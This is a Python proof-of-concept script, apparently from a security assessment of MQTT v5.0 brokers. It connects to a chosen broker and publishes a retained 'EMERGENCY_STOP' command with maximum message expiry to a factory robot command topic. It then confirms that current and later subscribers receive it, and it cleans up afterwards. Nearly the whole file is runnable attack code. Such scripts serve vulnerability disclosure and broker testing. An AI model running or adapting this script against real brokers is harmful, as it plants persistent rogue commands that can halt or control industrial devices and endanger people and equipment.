#!/usr/bin/env python3
"""
PoC #17 — Retained PUBLISH with Max Expiry Plants Permanent Commands (MQTT v5.0)

Vulnerability:
  An attacker sends a PUBLISH with retain=1 and Message Expiry Interval
  set to 0xFFFFFFFF (max ~136 years). This retained message persists
  indefinitely on the broker. Every future subscriber to that topic
  immediately receives the malicious command upon subscribing.

Tests:
  A) Current subscriber receives the malicious retained message
  B) New subscriber 5s later still receives the retained message

Usage:
  python poc.py --host <broker> --port 8883 --tls --username <u> --password <p>
"""

import argparse
import json
import ssl
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    from paho.mqtt.properties import Properties
    from paho.mqtt.packettypes import PacketTypes
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70
TOPIC = "factory/line1/robot1/cmd"
ATTACK_PAYLOAD = json.dumps({"command": "EMERGENCY_STOP", "source": "attacker"})


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}")


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}")


def make_client(args, client_id):
    c = mqtt.Client(CBV1, client_id=client_id, protocol=mqtt.MQTTv5)
    c._connect_timeout = 30
    if args.tls:
        if args.ca_cert or args.client_cert:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            if args.ca_cert:
                ctx.load_verify_locations(args.ca_cert)
            else:
                ctx.load_default_certs()
            if args.client_cert and args.client_key:
                ctx.load_cert_chain(args.client_cert, args.client_key)
            c.tls_set_context(ctx)
        else:
            c.tls_set()
    if args.username:
        c.username_pw_set(args.username, args.password)
    return c


def connect_wait(client, host, port):
    evt = threading.Event()
    client.on_connect = lambda *a: evt.set()
    client.connect(host, port, clean_start=True)
    client.loop_start()
    return evt.wait(timeout=15)


def clean_retained(args, topic):
    c = make_client(args, "cleaner-retain")
    if connect_wait(c, args.host, args.port):
        c.publish(topic, b'', qos=1, retain=True)
        time.sleep(1)
    c.loop_stop(); c.disconnect()


def main():
    parser = argparse.ArgumentParser(
        description="PoC #17 — Retained PUBLISH with Max Expiry")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=1883)
    parser.add_argument("--tls", action="store_true")
    parser.add_argument("--username", default=None)
    parser.add_argument("--password", default=None)
    parser.add_argument("--ca-cert", default=None)
    parser.add_argument("--client-cert", default=None)
    parser.add_argument("--client-key", default=None)
    args = parser.parse_args()

    banner("PoC #17 — Retained PUBLISH with Max Expiry Persistence")
    log(f"Target: {args.host}:{args.port}")

    clean_retained(args, TOPIC)
    time.sleep(1)

    # Test A: Current subscriber
    banner("Test A: Attacker publishes retained message with max expiry")

    received_a = []
    props_a = {}
    evt_a = threading.Event()

    def on_msg_a(c, u, msg):
        if not msg.payload:
            return
        received_a.append(msg.payload.decode())
        if msg.properties and hasattr(msg.properties, 'MessageExpiryInterval'):
            props_a["expiry"] = msg.properties.MessageExpiryInterval
        props_a["retain"] = msg.retain
        evt_a.set()

    sub_a = make_client(args, "victim-device-a")
    sub_a.on_message = on_msg_a
    if not connect_wait(sub_a, args.host, args.port):
        log("[ERROR] Subscriber A could not connect"); return 1
    sub_a.subscribe(TOPIC, qos=1)
    time.sleep(1)
    log(f"Subscriber connected on '{TOPIC}'")

    pub = make_client(args, "attacker-pub")
    if not connect_wait(pub, args.host, args.port):
        log("[ERROR] Publisher could not connect"); return 1

    pub_props = Properties(PacketTypes.PUBLISH)
    pub_props.MessageExpiryInterval = 0xFFFFFFFF
    pub.publish(TOPIC, ATTACK_PAYLOAD, qos=1, retain=True, properties=pub_props)
    log(f"Attacker published: retain=1, expiry=0xFFFFFFFF (~136 years)")
    log(f"  Topic:   {TOPIC}")
    log(f"  Payload: {ATTACK_PAYLOAD}")

    time.sleep(1)
    pub.loop_stop(); pub.disconnect()

    got_a = evt_a.wait(timeout=10)
    sub_a.loop_stop(); sub_a.disconnect()

    if got_a and received_a:
        log(f"Current subscriber received:")
        log(f"  Payload: {received_a[0]}")
        log(f"  Retain:  {props_a.get('retain')}")
        log(f"  Expiry:  {props_a.get('expiry', 'not present')}")
        log("[PASS] Current subscriber received the malicious command")
        pass_a = True
    else:
        log("[FAIL] Current subscriber did not receive message")
        pass_a = False

    # Test B: New subscriber after delay
    banner("Test B: New device connects 5s later — retained message still present?")
    log("Waiting 5 seconds...")
    time.sleep(5)

    received_b = []
    props_b = {}
    evt_b = threading.Event()

    def on_msg_b(c, u, msg):
        if not msg.payload:
            return
        received_b.append(msg.payload.decode())
        if msg.properties and hasattr(msg.properties, 'MessageExpiryInterval'):
            props_b["expiry"] = msg.properties.MessageExpiryInterval
        props_b["retain"] = msg.retain
        evt_b.set()

    sub_b = make_client(args, "victim-device-b")
    sub_b.on_message = on_msg_b
    if not connect_wait(sub_b, args.host, args.port):
        log("[ERROR] Subscriber B could not connect"); return 1
    sub_b.subscribe(TOPIC, qos=1)

    got_b = evt_b.wait(timeout=10)
    sub_b.loop_stop(); sub_b.disconnect()

    if got_b and received_b:
        log(f"New subscriber received retained message:")
        log(f"  Payload: {received_b[0]}")
        log(f"  Retain:  {props_b.get('retain')}")
        log(f"  Expiry:  {props_b.get('expiry', 'not present')}")
        log("[PASS] Retained malicious command persists after 5s")
        pass_b = True
    else:
        log("[FAIL] Retained message NOT received by new subscriber")
        pass_b = False

    # Cleanup
    clean_retained(args, TOPIC)

    # Summary
    banner("SUMMARY")
    log(f"Test A (current subscriber receives):      {'PASS' if pass_a else 'FAIL'}")
    log(f"Test B (new subscriber after 5s receives): {'PASS' if pass_b else 'FAIL'}")
    log("")

    if pass_a and pass_b:
        log("[VULNERABILITY CONFIRMED] Retained PUBLISH with Max Expiry Persistence")
        log("")
        log(f"A single PUBLISH (retain=1, expiry=0xFFFFFFFF) on '{TOPIC}'")
        log("plants a permanent malicious command that affects:")
        log("  - All current subscribers (immediate delivery)")
        log("  - All future subscribers (retained delivery on subscribe)")
        log("")
        log("The attacker needs only ONE publish to compromise every")
        log("device that ever subscribes to this command topic.")
        log("")
        expiry_a = props_a.get('expiry', 'N/A')
        expiry_b = props_b.get('expiry', 'N/A')
        log(f"Expiry reported to subscriber A: {expiry_a}")
        log(f"Expiry reported to subscriber B: {expiry_b}")
        if isinstance(expiry_b, int) and expiry_b > 86400:
            years = expiry_b / (365.25 * 24 * 3600)
            log(f"  Remaining expiry ≈ {years:.1f} years — effectively permanent")
        return 0
    elif pass_a and not pass_b:
        log("[PARTIAL] Broker does not support retained messages or capped expiry")
        return 1
    else:
        log("[NOT CONFIRMED]")
        return 1


if __name__ == "__main__":
    sys.exit(main())
